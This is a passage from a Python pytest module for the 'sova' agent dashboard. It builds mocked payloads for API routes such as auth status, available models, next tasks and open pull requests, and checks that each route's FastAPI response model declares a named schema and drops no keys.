    model_catalog._models_cache.clear()
    try:
        with (
            patch.object(model_catalog, "load_config", return_value=cfg),
            patch("sova.ipc.runtime.create_runtime", return_value=runtime),
        ):
            payload = await model_catalog.get_available_models(tmp_path, layer="runtime")
    finally:
        model_catalog._models_cache.clear()
    assert payload["models"]
    assert "honours_model_override" in payload
    return dict(payload)


async def _auth_logged_out_payload(tmp_path: Path) -> dict:
    """``get_auth_status()`` for a provider that reports no login (no account, a detail saying why)."""
    from sova.dashboard.services import setup_service

    provider = MagicMock()
    provider.check_available = AsyncMock(return_value=(False, "not logged in"))
    provider.get_auth_details = AsyncMock(return_value=None)
    cfg = types.SimpleNamespace(llm=types.SimpleNamespace(provider="claude-code", api_key=""))
    setup_service._auth_status_cache.clear()
    try:
        with (
            patch.object(setup_service, "load_config", return_value=cfg),
            patch("sova.llm.provider.create_provider", return_value=provider),
        ):
            payload = await setup_service.get_auth_status(tmp_path)
    finally:
        setup_service._auth_status_cache.clear()
    assert payload["authenticated"] is False
    assert payload["account"] is None
    return dict(payload)


async def _auth_misconfigured_payload(tmp_path: Path) -> dict:
    """``get_auth_status()`` when the provider cannot be built (an unknown type): reported, never raised."""
    from sova.dashboard.services import setup_service

    cfg = types.SimpleNamespace(llm=types.SimpleNamespace(provider="nope", api_key="k"))
    setup_service._auth_status_cache.clear()
    try:
        with (
            patch.object(setup_service, "load_config", return_value=cfg),
            patch("sova.llm.provider.create_provider", side_effect=ValueError("unknown provider")),
        ):
            payload = await setup_service.get_auth_status(tmp_path)
    finally:
        setup_service._auth_status_cache.clear()
    assert payload["detail"] == "unknown provider"
    return dict(payload)


async def _models_runtime_unavailable_payload(tmp_path: Path) -> dict:
    """``get_available_models()`` on the runtime layer when no runtime can be built (``_runtime_unavailable()``)."""
    from sova.settings import model_catalog

    cfg = types.SimpleNamespace(agent=types.SimpleNamespace(runtime="nope"), codex=None)
    model_catalog._models_cache.clear()
    try:
        with (
            patch.object(model_catalog, "load_config", return_value=cfg),
            patch("sova.ipc.runtime.create_runtime", side_effect=ValueError("unknown runtime")),
        ):
            payload = await model_catalog.get_available_models(tmp_path, layer="runtime")
    finally:
        model_catalog._models_cache.clear()
    assert payload["source"] == "unavailable"
    assert payload["honours_model_override"] is None
    return dict(payload)


async def _models_llm_payload(tmp_path: Path) -> dict:
    """``get_available_models()`` on the LLM layer when the provider cannot be built: the curated fallback."""
    from sova.config.models import LLMConfig
    from sova.settings import model_catalog

    cfg = types.SimpleNamespace(llm=LLMConfig())
    model_catalog._models_cache.clear()
    try:
        with (
            patch.object(model_catalog, "load_config", return_value=cfg),
            patch("sova.llm.provider.create_provider", side_effect=ValueError("no sdk")),
        ):
            payload = await model_catalog.get_available_models(tmp_path, layer="llm")
    finally:
        model_catalog._models_cache.clear()
    assert payload["layer"] == "llm"
    assert payload["models"]
    assert "honours_model_override" not in payload
    return dict(payload)


async def _next_tasks_payload(tmp_path: Path) -> dict:
    """``get_next_tasks()`` with one ranked issue: the ranker's input sources are faked, its payload is real."""
    from sova.dashboard.services import work_item_service
    from sova.supervisor.suitability import RankedTask, SuitabilityMode

    task = Task(
        id="42", title="Fix the login", state=TaskState.RESEARCHED, milestone="Phase 1", url="https://t.example/42"
    )
    ranked = RankedTask(
        task=task, rank=1, unblocks=2, phase=1, mode=SuitabilityMode.AUTONOMOUS, why=["priority:high", "unblocks:2"]
    )
    svc = "sova.dashboard.services.work_item_service"
    with (
        patch(f"{svc}.load_ranking_graph", AsyncMock(return_value=MagicMock(requested_issues=[]))),
        patch(f"{svc}.next_task_exclusions", AsyncMock(return_value=(set(), set()))),
        patch(f"{svc}.rank_and_count_next_tasks", return_value=([ranked], 3)),
    ):
        payload = await work_item_service.get_next_tasks(tmp_path, limit=5)
    assert payload["tasks"][0]["why"] == ["priority:high", "unblocks:2"]
    return dict(payload)


async def _open_prs_payload(tmp_path: Path) -> dict:
    """A PR row as ``_enrich_pr()`` builds it from a ``gh pr list`` entry."""
    import time

    raw = {
        "number": 7,
        "title": "Fix the login",
        "headRefName": "fix/issue-42",
        "headRefOid": "abc123",
        "url": "https://github.example/o/r/pull/7",
        "state": "OPEN",
        "isDraft": False,
        "reviewDecision": "REVIEW_REQUIRED",
        "statusCheckRollup": [{"status": "COMPLETED", "conclusion": "FAILURE", "name": "ci"}],
        "author": {"login": "octo"},
        "createdAt": "2026-12-01T00:00:00Z",
        "labels": [{"name": "type: bug"}],
        "body": "Closes #42",
    }
    row = pr_state._enrich_pr(raw, time.time())
    assert row["linked_issue"] == 42
    return {"prs": [row]}


# Built by the real service where the route's payload comes from one (see the builders above). The rest keep a
# literal because their service spawns a process or writes to the tracker or an LLM (start, create-issues,
# complexity) or answers one integer (dismiss).
_ROUND_TRIP_PAYLOADS: dict[str, tuple[str, str, object]] = {
    "work-items": ("GET", "/api/agents/work-items", _work_items_payload),
    "next-tasks": ("GET", "/api/agents/next-tasks", _next_tasks_payload),
    "active": ("GET", "/api/agents/active", _active_payload),
    "interrupted": ("GET", "/api/agents/interrupted", _interrupted_payload),
    "dismiss": ("POST", "/api/agents/interrupted/dismiss", {"dismissed": 2}),
    "start": (
        "POST",
        "/api/agents/start",
        {"status": "started", "pid": 4242, "run_id": 7, "role": "developer", "warnings": ["Model ignored"]},
    ),
    "complexity": (
        "GET",
        "/api/agents/issue/{issue_number}/complexity",
        {
            "complexity": "complex",
            "suggested_model": "opus",
            "suggested_model_id": "claude-opus-5",
            "reason": "complex tier",
            "confirm_model": "complex_only",
            "suitability": {"mode": "epic", "reasons": [{"source": "label", "value": "type: epic"}]},
        },
    ),
    "create-issues": (
        "POST",
        "/api/agents/planner/create-issues",
        {"created": [{"number": "12", "url": "https://t.example/12", "title": "Add docs", "dropped_labels": ["x"]}]},
    ),
    "auth-status": ("GET", "/api/auth/status", _auth_status_payload),
    "auth-status-logged-out": ("GET", "/api/auth/status", _auth_logged_out_payload),
    "auth-status-misconfigured": ("GET", "/api/auth/status", _auth_misconfigured_payload),
    "connections": ("GET", "/api/connections", _connections_payload),
    "handoff": ("GET", "/api/handoff", _handoff_payload),
    "models": ("GET", "/api/models/available", _models_payload),
    "models-runtime-unavailable": ("GET", "/api/models/available", _models_runtime_unavailable_payload),
    "models-llm": ("GET", "/api/models/available", _models_llm_payload),
    "system-metrics": ("GET", "/api/resources/system/metrics", _system_metrics_payload),
    "prs-open": ("GET", "/api/prs/open", _open_prs_payload),
    "work-history": ("GET", "/api/work/history", _history_payload),
    "work-history-grouped": ("GET", "/api/work/history", _grouped_history_payload),
}


@pytest.fixture(scope="module")
def typed_routes_app(tmp_path_factory: pytest.TempPathFactory) -> object:
    """The single-project dashboard app, built once: only its routes and OpenAPI document are read.

    The default project ``create_app()`` sets is undone at once, so no other test resolves this app's project.
    """
    from sova.dashboard.app import create_app

    with restored_default_project():
        app = create_app(project_dir=tmp_path_factory.mktemp("typed-routes"))
    return app


class TestAgentsPageResponseSchemas:
    """Every route the Agents page reads declares a named response model that passes its payload through whole.

    FastAPI validates a response against its model and drops any key the model does not declare, at every level,
    so a model that misses a key the service emits silently removes it from the wire.
    """

    @staticmethod
    def _response_model(app: object, method: str, path: str) -> object:
        from fastapi import routing

        for context in routing.iter_route_contexts(app.routes):  # type: ignore[attr-defined]
            if context.path == path and method in context.methods:
                return context.route.response_model
        raise AssertionError(f"no {method} {path} route")

    def test_a_run_row_with_null_legacy_columns_still_validates(self) -> None:
        """A database migrated from the initial schema lets ``branch_name`` and ``project_slug`` be NULL: the
        interrupted banner's rows must still match ``RunListEntry`` (a mismatch is a 500 on the banner poll)."""
        from datetime import datetime, timezone
        from decimal import Decimal

        from pydantic import TypeAdapter

        from sova.dashboard.services.work_service import RunListEntry, _run_to_dict
        from sova.db.models import TaskRun

        run = TaskRun(
            id=9,
            issue_number=None,
            role="command:review",
            status="interrupted",
            branch_name=None,
            project_slug=None,
            total_cost_usd=Decimal("0"),
            started_at=datetime(2026, 12, 9, tzinfo=timezone.utc),
        )
        run.resource_summary = None
        row = _run_to_dict(run)
        assert (row["branch_name"], row["project_slug"]) == (None, None)  # the wire value is not reshaped
        TypeAdapter(RunListEntry).validate_python(row)

    def test_every_endpoint_the_agents_page_fetches_is_a_typed_route(self) -> None:
        """``_TYPED_ROUTES`` is hand-listed: an endpoint the page starts fetching cannot stay off it (and untyped)."""
        consumed = _agents_page_api_paths()
        assert {"/api/agents/active", "/api/work/history"} <= consumed  # the scan still sees the modules' calls
        assert consumed - {path for _, path in _TYPED_ROUTES} == set()

    @pytest.mark.parametrize(("method", "path"), _TYPED_ROUTES, ids=[f"{m} {p}" for m, p in _TYPED_ROUTES])
    def test_route_declares_a_named_response_schema(self, typed_routes_app: object, method: str, path: str) -> None:
        app = typed_routes_app
        names = _response_model_names(self._response_model(app, method, path))
        openapi = app.openapi()  # type: ignore[attr-defined]
        ok_schema = openapi["paths"][path][method.lower()]["responses"]["200"]["content"]["application/json"]["schema"]
        assert names - {"dict"} == names
        assert names <= openapi["components"]["schemas"].keys()
        assert _schema_refs(ok_schema) == names

    @pytest.mark.usefixtures("reset_db_rows")
    @pytest.mark.parametrize("case", list(_ROUND_TRIP_PAYLOADS))
    async def test_response_model_keeps_every_key_of_a_populated_payload(
        self, typed_routes_app: object, case: str, tmp_path: Path
    ) -> None:
        from fastapi.encoders import jsonable_encoder
        from pydantic import TypeAdapter

        method, path, source = _ROUND_TRIP_PAYLOADS[case]
        payload = await source(tmp_path) if callable(source) else source
        adapter = TypeAdapter(self._response_model(typed_routes_app, method, path))
        assert adapter.dump_python(adapter.validate_python(payload), mode="json") == jsonable_encoder(payload)
